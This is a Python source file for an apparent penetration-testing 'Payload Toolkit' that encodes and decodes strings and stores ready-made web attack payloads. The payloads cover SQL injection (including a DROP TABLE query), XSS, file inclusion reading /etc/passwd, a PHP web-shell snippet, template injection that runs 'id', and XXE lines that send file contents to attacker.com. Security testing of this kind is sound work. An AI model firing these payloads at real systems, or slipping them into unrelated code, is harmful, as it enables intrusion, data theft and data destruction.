"""
Payload Toolkit for ROCKED v2.0
Encode/decode payloads and generate attack payloads for security testing.
"""

import base64
import html
import urllib.parse
import binascii
import unicodedata
from typing import Dict, List, Tuple
from dataclasses import dataclass, asdict


@dataclass
class PayloadResult:
    """Structure for payload operation results."""
    original: str
    encoded: str
    encoding_type: str
    success: bool
    error_message: str = None

    def to_dict(self) -> dict:
        """Convert to dictionary."""
        return asdict(self)


class PayloadToolkit:
    """Toolkit for encoding/decoding payloads and generating attack patterns."""

    # Common SQLi payloads
    SQLi_PAYLOADS = {
        'basic_union': "' UNION SELECT NULL,NULL,NULL--",
        'time_based': "' AND SLEEP(5)--",
        'error_based': "' AND extractvalue(rand(),concat(0x3a,version()))--",
        'boolean_based': "' OR '1'='1",
        'stacked_queries': "'; DROP TABLE users;--",
        'comment_bypass': "' /*! OR */ '1'='1",
        'alternative_encoding': "' /*!50000 AND */ '1'='1",
    }

    # Common XSS payloads
    XSS_PAYLOADS = {
        'basic_script': '<script>alert("XSS")</script>',
        'event_handler': '<img src=x onerror=alert("XSS")>',
        'svg_injection': '<svg onload=alert("XSS")>',
        'iframe': '<iframe src="javascript:alert(\'XSS\')"></iframe>',
        'dom_based': '<div id=x></div><script>document.getElementById("x").innerHTML="XSS"</script>',
        'attribute_escape': '"><script>alert("XSS")</script>',
        'data_uri': '<a href="data:text/html,<script>alert(\'XSS\')</script>">link</a>',
        'mouse_event': '<body onmouseover=alert("XSS")>',
    }

    # Common LFI payloads
    LFI_PAYLOADS = {
        'basic_lfi': '../../etc/passwd',
        'with_null_byte': '../../etc/passwd%00',
        'php_filter': 'php://filter/convert.base64-encode/resource=../index.php',
        'php_input': 'php://input',
        'expect_wrapper': 'expect://id',
        'zip_wrapper': 'zip:///tmp/archive.zip%23shell.php',
        'glob_pattern': 'glob:///etc/pass*',
        'data_uri': 'data://text/plain,<?php system($_GET["cmd"]); ?>',
    }

    # Common SSTI payloads
    SSTI_PAYLOADS = {
        'jinja2_basic': '{{ 7*7 }}',
        'jinja2_code_exec': '{{ self.__init__.__globals__.__builtins__.__import__("os").popen("id").read() }}',
        'twig_basic': '{{ 7*7 }}',
        'velocity_basic': '#set($x=1)$x',
        'freemarker_basic': '<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }',
        'handlebars_basic': '{{lookup this "constructor"}}',
        'express_basic': '#{7*7}',
    }

    # Common XXE payloads
    XXE_PAYLOADS = {
        'basic_xxe': '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        'parameter_entity': '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]>',
        'billion_laughs': '<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;">]><lolz>&lol2;</lolz>',
        'external_dtd': '<!DOCTYPE foo [<!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">%dtd;]>',
        'blind_xxe': '<!DOCTYPE foo [<!ENTITY % file SYSTEM "file:///etc/passwd"><!ENTITY % dtd SYSTEM "http://attacker.com/exfil.php?data=%file;">%dtd;]>',
    }

    @staticmethod
    def encode_url(payload: str) -> PayloadResult:
        """Encode payload as URL-encoded string."""
        try:
            encoded = urllib.parse.quote(payload)
            return PayloadResult(
                original=payload,
                encoded=encoded,
                encoding_type='URL',
                success=True
            )
        except Exception as e:
            return PayloadResult(
                original=payload,
                encoded='',
                encoding_type='URL',
                success=False,
                error_message=str(e)
            )

    @staticmethod
    def decode_url(payload: str) -> PayloadResult:
        """Decode URL-encoded payload."""
        try:
            decoded = urllib.parse.unquote(payload)
            return PayloadResult(
                original=payload,
                encoded=decoded,
                encoding_type='URL_DECODE',
                success=True
            )
        except Exception as e:
            return PayloadResult(
                original=payload,
                encoded='',
                encoding_type='URL_DECODE',
                success=False,
                error_message=str(e)
            )

    @staticmethod
    def encode_base64(payload: str) -> PayloadResult:
        """Encode payload as Base64."""
        try:
            encoded = base64.b64encode(payload.encode()).decode()
            return PayloadResult(
                original=payload,
                encoded=encoded,
                encoding_type='Base64',
                success=True
            )
        except Exception as e:
            return PayloadResult(
                original=payload,
                encoded='',
                encoding_type='Base64',
                success=False,
                error_message=str(e)
            )

    @staticmethod
    def decode_base64(payload: str) -> PayloadResult:
        """Decode Base64-encoded payload."""
        try:
            decoded = base64.b64decode(payload).decode()
            return PayloadResult(
                original=payload,
                encoded=decoded,
                encoding_type='Base64_DECODE',
                success=True
            )
        except Exception as e:
            return PayloadResult(
                original=payload,
                encoded='',
                encoding_type='Base64_DECODE',
                success=False,
                error_message=str(e)
            )

    @staticmethod
    def encode_hex(payload: str) -> PayloadResult:
        """Encode payload as hexadecimal."""
        try:
            encoded = payload.encode().hex()
            return PayloadResult(
                original=payload,
                encoded=encoded,
                encoding_type='Hex',
                success=True
            )
        except Exception as e:
            return PayloadResult(
                original=payload,
                encoded='',
                encoding_type='Hex',
                success=False,
                error_message=str(e)
            )

    @staticmethod
    def decode_hex(payload: str) -> PayloadResult:
        """Decode hexadecimal payload."""
        try:
            decoded = bytes.fromhex(payload).decode()
            return PayloadResult(
                original=payload,
                encoded=decoded,
                encoding_type='Hex_DECODE',
                success=True
            )
        except Exception as e:
            return PayloadResult(
                original=payload,
                encoded='',
                encoding_type='Hex_DECODE',
                success=False,
                error_message=str(e)
            )

    @staticmethod
    def encode_html(payload: str) -> PayloadResult:
        """Encode payload as HTML entities."""
        try:
            encoded = html.escape(payload)
            return PayloadResult(
                original=payload,
                encoded=encoded,
                encoding_type='HTML',
                success=True
            )
        except Exception as e:
            return PayloadResult(
                original=payload,
                encoded='',
                encoding_type='HTML',
                success=False,
                error_message=str(e)
            )

    @staticmethod
    def decode_html(payload: str) -> PayloadResult:
        """Decode HTML entities."""
        try:
            decoded = html.unescape(payload)
            return PayloadResult(
                original=payload,
                encoded=decoded,
                encoding_type='HTML_DECODE',
                success=True
            )
        except Exception as e:
            return PayloadResult(
                original=payload,
                encoded='',
                encoding_type='HTML_DECODE',
                success=False,
                error_message=str(e)
            )

    @staticmethod
    def encode_unicode_escape(payload: str) -> PayloadResult:
        """Encode payload as Unicode escape sequences."""
        try:
            encoded = ''.join(f'\\u{ord(char):04x}' for char in payload)
            return PayloadResult(
                original=payload,
                encoded=encoded,
                encoding_type='Unicode',
                success=True
            )
        except Exception as e:
            return PayloadResult(
                original=payload,
                encoded='',
                encoding_type='Unicode',
                success=False,
                error_message=str(e)
            )

    @staticmethod
    def encode_binary(payload: str) -> PayloadResult:
        """Encode payload as binary representation."""
        try:
            encoded = ' '.join(format(ord(char), '08b') for char in payload)
            return PayloadResult(
                original=payload,
                encoded=encoded,
                encoding_type='Binary',
                success=True
            )
        except Exception as e:
            return PayloadResult(
                original=payload,
                encoded='',
                encoding_type='Binary',
                success=False,
                error_message=str(e)
            )

    @staticmethod
    def decode_binary(payload: str) -> PayloadResult:
        """Decode binary representation to text."""
        try:
            bytes_list = [int(b, 2) for b in payload.split()]
            decoded = ''.join(chr(byte) for byte in bytes_list)
            return PayloadResult(
                original=payload,
                encoded=decoded,
                encoding_type='Binary_DECODE',
                success=True
            )
        except Exception as e:
            return PayloadResult(
                original=payload,
                encoded='',
                encoding_type='Binary_DECODE',
                success=False,
                error_message=str(e)
            )

    def get_sqli_payloads(self) -> Dict[str, str]:
        """Get all SQLi test payloads."""
        return self.SQLi_PAYLOADS.copy()

    def get_xss_payloads(self) -> Dict[str, str]:
        """Get all XSS test payloads."""
        return self.XSS_PAYLOADS.copy()

    def get_lfi_payloads(self) -> Dict[str, str]:
        """Get all LFI test payloads."""
        return self.LFI_PAYLOADS.copy()

    def get_ssti_payloads(self) -> Dict[str, str]:
        """Get all SSTI test payloads."""
        return self.SSTI_PAYLOADS.copy()

    def get_xxe_payloads(self) -> Dict[str, str]:
        """Get all XXE test payloads."""
        return self.XXE_PAYLOADS.copy()

    def generate_encoded_payloads(self, payload: str, encodings: List[str] = None) -> List[PayloadResult]:
        """
        Generate payload with multiple encoding methods.

        Args:
            payload: Original payload
            encodings: List of encoding types to apply

        Returns:
            List of encoded payloads
        """
        if encodings is None:
            encodings = ['URL', 'Base64', 'Hex', 'HTML', 'Binary']

        results = []
        encoding_map = {
            'URL': self.encode_url,
            'Base64': self.encode_base64,
            'Hex': self.encode_hex,
            'HTML': self.encode_html,
            'Binary': self.encode_binary,
            'Unicode': self.encode_unicode_escape,
        }

        for encoding in encodings:
            if encoding in encoding_map:
                result = encoding_map[encoding](payload)
                results.append(result)

        return results

    def get_xss_payload(self, payload_type: str = 'basic_script') -> Dict[str, str]:
        """Get specific XSS payload by type."""
        return {
            'type': payload_type,
            'payload': self.XSS_PAYLOADS.get(payload_type, '')
        }

    def get_sqli_payload(self, payload_type: str = 'basic_union') -> Dict[str, str]:
        """Get specific SQLi payload by type."""
        return {
            'type': payload_type,
            'payload': self.SQLi_PAYLOADS.get(payload_type, '')
        }

    def get_lfi_payload(self, payload_type: str = 'basic_lfi') -> Dict[str, str]:
        """Get specific LFI payload by type."""
        return {
            'type': payload_type,
            'payload': self.LFI_PAYLOADS.get(payload_type, '')
        }

    def get_ssti_payload(self, payload_type: str = 'jinja2_basic') -> Dict[str, str]:
        """Get specific SSTI payload by type."""
        return {
            'type': payload_type,
            'payload': self.SSTI_PAYLOADS.get(payload_type, '')
        }

    def get_xxe_payload(self, payload_type: str = 'basic_xxe') -> Dict[str, str]:
        """Get specific XXE payload by type."""
        return {
            'type': payload_type,
            'payload': self.XXE_PAYLOADS.get(payload_type, '')
        }
